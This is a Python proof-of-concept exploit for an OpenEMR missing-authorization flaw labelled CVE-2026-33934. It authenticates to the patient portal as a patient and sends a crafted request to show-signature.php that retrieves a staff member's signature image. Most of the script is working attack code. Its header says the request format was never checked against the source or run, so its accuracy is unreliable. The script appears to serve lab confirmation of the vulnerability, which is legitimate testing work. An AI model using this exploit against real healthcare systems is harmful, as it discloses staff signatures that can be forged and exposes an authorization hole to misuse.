#!/usr/bin/env python3
"""
CVE-2026-33934 - OpenEMR Staff Signature Disclosure (Missing Authorization).
Synthesized PoC, read/disclosure confirm path only (never submits a signature).

Endpoint: POST /portal/sign/lib/show-signature.php (JSON body), called from an
authenticated PATIENT PORTAL session. probe-file = staff user id whose signature
is requested.

Preconditions:
  - --user/--password are patient-portal credentials (not a staff login).
  - The probed staff user has a drawn signature on file (an onsite_signatures row,
    type 'admin-signature'). Without one there is nothing to disclose, and this
    PoC reports NOT CONFIRMED rather than guessing.

NOTE: the request format is based on knowledge of the endpoint; it was not checked
against the deployed source, and this revision has not been run against the lab.

Exit: 0 confirmed, 2 not confirmed, 3 env error.
"""
import argparse, json, re, sys, urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
try:
    import requests
except ImportError:
    print("Error: requests library required.", file=sys.stderr); sys.exit(3)

def authenticate(s, target, user, password, email, site):
    """Log in to the patient portal; return the landing page HTML."""
    try:
        # The portal index must be loaded first: it initialises the login session.
        s.get(f"{target}/portal/index.php", params={"site": site},
              verify=False, timeout=30)
        r = s.post(f"{target}/portal/get_patient_info.php",
                   data={"uname": user, "pass": password, "passaddon": email,
                         "languageChoice": "1"},
                   verify=False, allow_redirects=False, timeout=30)
        loc = r.headers.get("Location", "")
        # Failed portal logins redirect back to index.php with a &w marker.
        if r.status_code not in (301, 302, 303) or not loc or "&w" in loc:
            print(f"Portal authentication failed (HTTP {r.status_code})", file=sys.stderr)
            sys.exit(3)
        home = s.get(f"{target}/portal/home.php", verify=False,
                     allow_redirects=True, timeout=30)
    except requests.RequestException as e:
        print(f"Connection error during authentication: {e}", file=sys.stderr); sys.exit(3)
    return home.text

def find_image(value):
    """Return the first non-empty image data URI in a decoded JSON response."""
    if isinstance(value, str):
        m = re.match(r"\s*(data:image/[\w.+-]+;base64,[A-Za-z0-9+/=]{16,})", value)
        return m.group(1) if m else None
    if isinstance(value, dict):
        value = list(value.values())
    if isinstance(value, list):
        for item in value:
            found = find_image(item)
            if found:
                return found
    return None

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target","-t",required=True)
    p.add_argument("--user","-u",default="admin")
    p.add_argument("--password","-p","-P",dest="password",default="pass")
    p.add_argument("--site","-s",default="default")
    p.add_argument("--probe-file","-f",dest="probe",default="1")
    p.add_argument("--email",default=None)
    a = p.parse_args()
    target = a.target.rstrip("/")
    tgt_user = a.probe if a.probe and "/" not in a.probe else "1"
    # Stage 0 provisions portal patients with the address <login>@example.com
    email = a.email or f"{a.user}@example.com"
    s = requests.Session(); s.headers.update({"User-Agent":"Mozilla/5.0"})
    print(f"[*] Target: {target}  Portal user: {a.user}  Requesting signature of staff id: {tgt_user}")
    print("[*] Authenticating to patient portal...")
    home = authenticate(s, target, a.user, a.password, email, a.site)
    print("[+] Portal authentication successful")

    # Use the logged-in patient's own pid when the portal page exposes it.
    m = re.search(r"\bcpid\s*=\s*[\"']?(\d+)", home)
    payload = {"pid": m.group(1) if m else "0", "user": tgt_user,
               "is_portal": 1, "type": "admin-signature"}
    url = f"{target}/portal/sign/lib/show-signature.php"
    try:
        r = s.post(url, params={"site": a.site}, json=payload, verify=False,
                   allow_redirects=False, timeout=30)
    except requests.RequestException as e:
        print(f"Connection error: {e}", file=sys.stderr); sys.exit(3)

    body = r.text.strip()
    print(f"[*] POST show-signature.php  Status: {r.status_code}  Length: {len(body)} bytes")
    try:
        decoded = json.loads(body)
    except ValueError:
        decoded = body

    image = find_image(decoded) if r.status_code == 200 else None
    if image:
        print("="*60); print(image[:300]); print("="*60)
        print(f"[+] CONFIRMED: signature image of staff id {tgt_user} disclosed to a portal patient")
        print("[+] CVE-2026-33934 signature disclosure confirmed!"); sys.exit(0)

    print(f"[*] Response: {body[:300]!r}")
    if "waiting" in body.lower():
        print(f"[-] Staff id {tgt_user} appears to have no signature on file; "
              "seed an 'admin-signature' row in Stage 0 and re-run")
    print("[-] NOT CONFIRMED: no signature image disclosed"); sys.exit(2)

if __name__ == "__main__":
    main()
